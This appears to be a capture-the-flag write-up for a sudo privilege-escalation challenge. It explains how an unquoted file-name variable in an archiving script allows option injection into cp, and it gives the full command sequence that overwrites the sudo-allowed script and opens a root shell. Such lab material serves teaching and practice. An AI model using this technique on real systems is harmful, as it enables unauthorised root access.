**Level**: Hard
**Sudo Rule**: `localuser19    ALL=(ALL) NOPASSWD: /usr/local/bin/dir_archive.sh`

**Notes**: This is _variations on the copy theme take V_. A technique similar to challenge 3 is required  to make it work, with some additional steps to get the command line flags into place.

The exploit is possible because the shell script does not escape file names here:
```
for F in * ; do
    /bin/cp $F /archives/${DIR}
done

```

That $F is unescaped input from the file names in the current working directory. Files can be created that contain the flags, spaces, and filenames we need to repeat the exploit from Challenge 3. 

Yes, sudo /usr/local/bin/dir_archive.sh has to be run twice.


Solution:
```
sudo -l
cat /usr/local/bin/dir_archive.sh


mkdir /tmp/files
cd /tmp/files


ln -s /usr/local/bin/dir_archive.sh link
cp --help
touch ./'-d link'
sudo /usr/local/bin/dir_archive.sh
ls -l /archives/file/link
rm ./'-d link'
rm link
cat  > link <<EOF
#!/bin/sh
/bin/bash
EOF
sudo /usr/local/bin/dir_archive.sh
sudo /usr/local/bin/dir_archive.sh
id

```